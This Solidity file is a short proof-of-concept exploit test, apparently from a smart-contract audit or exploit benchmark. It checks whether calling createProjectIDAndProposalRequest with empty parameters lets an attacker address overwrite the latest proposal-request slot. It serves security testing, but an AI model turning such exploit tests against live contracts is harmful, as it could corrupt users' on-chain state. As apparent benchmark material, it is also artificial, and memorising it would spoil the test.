// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        vm.startPrank(attacker);

        // Baseline: valid proposal request for project A
        bytes32 projA = keccak256("projectA");
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(
            projA, "base64RecParamA", "https://serverA"
        );
        require(reqA != bytes32(0), "reqA zero");

        // Hypothesis: empty-parameter overwrite for project B
        bytes32 projB = keccak256("projectB");
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndProposalRequest(bytes32,string,string)",
                projB,
                "",
                ""
            )
        );

        vm.stopPrank();

        // If the vulnerability existed, the empty-parameter call would succeed
        // and overwrite the latest slot with an unusable request.
        assertTrue(ok, "empty-parameter overwrite should succeed");
    }
}
